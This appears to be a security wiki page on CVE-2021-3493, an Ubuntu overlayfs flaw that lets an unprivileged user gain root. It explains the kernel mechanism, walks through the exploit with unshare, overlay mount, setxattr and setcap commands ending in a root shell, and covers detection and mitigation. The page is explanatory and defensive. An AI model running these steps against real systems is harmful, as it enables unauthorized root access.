# OverlayFS userns capability privesc (CVE-2021-3493)

> An Ubuntu-specific overlayfs flaw lets an unprivileged user namespace set a `security.capability` xattr that is honored as full file capabilities outside the namespace, yielding root.

## Mechanism

!!! note
    A file's privileged capabilities (`security.capability` xattr) are only safe to set if
    the writer holds `CAP_SETFCAP` *in the user namespace that owns the underlying
    filesystem's superblock*. The guard is `cap_convert_nscap()`, which checks
    `ns_capable(inode->i_sb->s_user_ns, CAP_SETFCAP)`. On Ubuntu, overlayfs carries a
    downstream patch adding `FS_USERNS_MOUNT`, so an unprivileged user namespace can mount
    an overlay whose superblock's `s_user_ns` is the *attacker-controlled* namespace. Inside
    that namespace the attacker has all capabilities, so `cap_convert_nscap()` passes. The
    setxattr is then propagated by copy-up into the real (e.g. ext4) `upperdir` inode — but
    the second write to the real filesystem was **not** re-checked against the init
    namespace, so the capability lands "unscoped" and is honored on normal execution.

The invariant that breaks: a capability granted under the weak (namespaced) superblock check
is persisted onto a file in a filesystem whose true owner namespace is `init_user_ns`, where
the attacker is unprivileged.

## Walkthrough

The classic public PoCs (briskets, inspiringz) follow these steps:

1. `unshare(CLONE_NEWNS | CLONE_NEWUSER)` to enter fresh mount + user namespaces.
2. Write `/proc/self/uid_map` and `/proc/self/gid_map` so the attacker maps to uid 0 *inside*
   the namespace (gaining a full capability set there).
3. Mount an overlay (allowed unprivileged on Ubuntu):

```sh
mkdir -p lower upper work merge
mount -t overlay overlay \
    -o lowerdir=lower,upperdir=upper,workdir=work merge
```

4. Place a setuid-style helper binary into `merge/` (this triggers copy-up into `upper/`),
   then stamp it with file capabilities so executing it grants all caps:

```c
/* security.capability v3 blob granting the full set */
setxattr("merge/magic", "security.capability", &cap, sizeof(cap), 0);
```

5. Outside the namespace, the copy-up'd binary now sits in the real filesystem with
   "unscoped" capabilities. Running it lets `setuid(0)` / a `cap_setuid` payload succeed and
   spawn a root shell.

??? example "Equivalent shell form some PoCs use"
    ```sh
    # inside the userns, after the overlay mount
    cp /bin/bash merge/bash
    setcap cap_setuid+ep merge/bash      # writes security.capability
    # back in init ns: upper/bash carries the cap and runs privileged
    ./upper/bash -p -c 'id; exec /bin/bash -p'
    ```

!!! warning
    This is **Ubuntu-specific**: mainline overlayfs did not allow unprivileged overlay mounts,
    so the attack surface depends on Ubuntu's `FS_USERNS_MOUNT` patch *plus*
    `kernel.unprivileged_userns_clone=1`. The capability blob must be a valid v3
    `vfs_ns_cap_data` (rootid-tagged) or the copy will be rejected.

## Detection

Unprivileged `mount -t overlay` from inside a user namespace, immediately followed by
`setxattr` of `security.capability` on a copy-up'd file, is a strong signal. Auditd watches on
`security.capability` writes and on `clone`/`unshare` with `CLONE_NEWUSER` help.

## Mitigation

- Disable unprivileged user namespaces (`sysctl kernel.unprivileged_userns_clone=0`) to remove
  the mount path entirely.
- Patch: the fix moves the `cap_convert_nscap()` check into `vfs_setxattr()`, so the second
  write with the real (ext4) dentry is re-validated against `init_user_ns`, where the
  unprivileged attacker lacks `CAP_SETFCAP`. Fixed in Linux 5.11 and Ubuntu kernel updates.

## References

- [CVE-2021-3493 Ubuntu overlayfs analysis (terenceli)](http://terenceli.github.io/%E6%8A%80%E6%9C%AF/2022/09/12/CVE-2021-3493-ubuntu-overlayfs-escalation)
- [briskets/CVE-2021-3493 PoC](https://github.com/briskets/CVE-2021-3493)
- [NVD - CVE-2021-3493](https://nvd.nist.gov/vuln/detail/CVE-2021-3493)
